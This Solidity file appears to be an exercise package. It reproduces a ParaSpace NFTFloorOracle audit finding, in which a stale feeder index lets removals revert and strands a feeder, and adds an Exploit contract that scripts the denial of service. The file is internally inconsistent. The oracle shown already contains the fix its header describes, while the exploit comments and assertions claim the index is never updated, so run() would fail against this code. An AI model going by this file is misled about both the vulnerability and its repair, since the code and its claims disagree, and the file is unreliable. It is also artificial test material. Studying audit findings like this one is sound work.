// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/*  ParaSpace - [H-01] Data corruption in NFTFloorOracle; Denial of Service
    (Code4rena 2022-11-paraspace; #25723, reporter csanuragjain)
    SYNTHETIC, cheatcode-free reduction for the EVM Playground.
    The original _removeFeeder swap+popped without updating the moved feeder's
    index, so a later remove read past the array. This copy follows paraspace-core
    780ff794: require the stored index matches, and if the feeder is not last,
    write feederPositionMap[lastFeeder].index before pop. */

contract NFTFloorOracle {
    struct FeederPosition {
        bool registered;
        uint8 index;
    }

    address[] public feeders;
    mapping(address => FeederPosition) public feederPositionMap;

    function feederCount() external view returns (uint256) {
        return feeders.length;
    }

    function addFeeder(address _feeder) external {
        require(!feederPositionMap[_feeder].registered, "exists");
        feeders.push(_feeder);
        feederPositionMap[_feeder].index = uint8(feeders.length - 1);
        feederPositionMap[_feeder].registered = true;
    }

    function addFeeders(address[] calldata list) external {
        for (uint256 i = 0; i < list.length; i++) {
            address f = list[i];
            require(!feederPositionMap[f].registered, "exists");
            feeders.push(f);
            feederPositionMap[f].index = uint8(feeders.length - 1);
            feederPositionMap[f].registered = true;
        }
    }

    function removeFeeder(address _feeder) external {
        _removeFeeder(_feeder);
    }

    function _removeFeeder(address _feeder) internal {
        require(feederPositionMap[_feeder].registered, "not exist");
        uint8 feederIndex = feederPositionMap[_feeder].index;
        require(feeders[feederIndex] == _feeder, "NFTOracle: feeder mismatched");
        address lastFeeder = feeders[feeders.length - 1];
        if (_feeder != lastFeeder) {
            feeders[feederIndex] = lastFeeder;
            feederPositionMap[lastFeeder].index = feederIndex;
        }
        feeders.pop();
        delete feederPositionMap[_feeder];
    }

    function indexOf(address f) external view returns (uint8) {
        return feederPositionMap[f].index;
    }
}

contract Exploit {
    NFTFloorOracle public oracle; // CREATE 1 - vulnerable

    address internal constant feederA = 0x5B38Da6a701c568545dCfcB03FcB875f56beddC4;
    address internal constant feederB = 0xAb8483F64d9C6d1EcF9b849Ae677dD3315835cb2;
    address internal constant feederC = 0x4B20993Bc481177ec7E8f571ceCaE8A9e22C02db;

    bool public removeCReverted;
    bool public mapCorrupted;

    constructor() {
        oracle = new NFTFloorOracle();
    }

    function run() external {
        address[] memory initialFeeders = new address[](3);
        initialFeeders[0] = feederA;
        initialFeeders[1] = feederB;
        initialFeeders[2] = feederC;
        oracle.addFeeders(initialFeeders);

        require(oracle.feederCount() == 3, "setup");
        require(oracle.indexOf(feederA) == 0, "A@0");
        require(oracle.indexOf(feederB) == 1, "B@1");
        require(oracle.indexOf(feederC) == 2, "C@2");

        // Remove middle feeder B - C is swapped into index 1, but map still says C@2.
        oracle.removeFeeder(feederB);

        require(oracle.feederCount() == 2, "after B");
        // Map for C still stores stale index 2 (was not updated after swap).
        require(oracle.indexOf(feederC) == 2, "C map not updated");
        mapCorrupted = true;

        // Try remove C - OOB access on feeders[2] when length is 2 → revert.
        (bool ok,) = address(oracle).call(
            abi.encodeWithSelector(NFTFloorOracle.removeFeeder.selector, feederC)
        );
        require(!ok, "remove C should revert OOB");
        removeCReverted = true;

        // C is stuck forever; cannot remove malfunctioning feeder.
        require(oracle.feederCount() == 2, "C still present");
        (bool reg,) = oracle.feederPositionMap(feederC);
        require(reg, "C still registered");
        require(mapCorrupted && removeCReverted, "harm not demonstrated");
    }
}
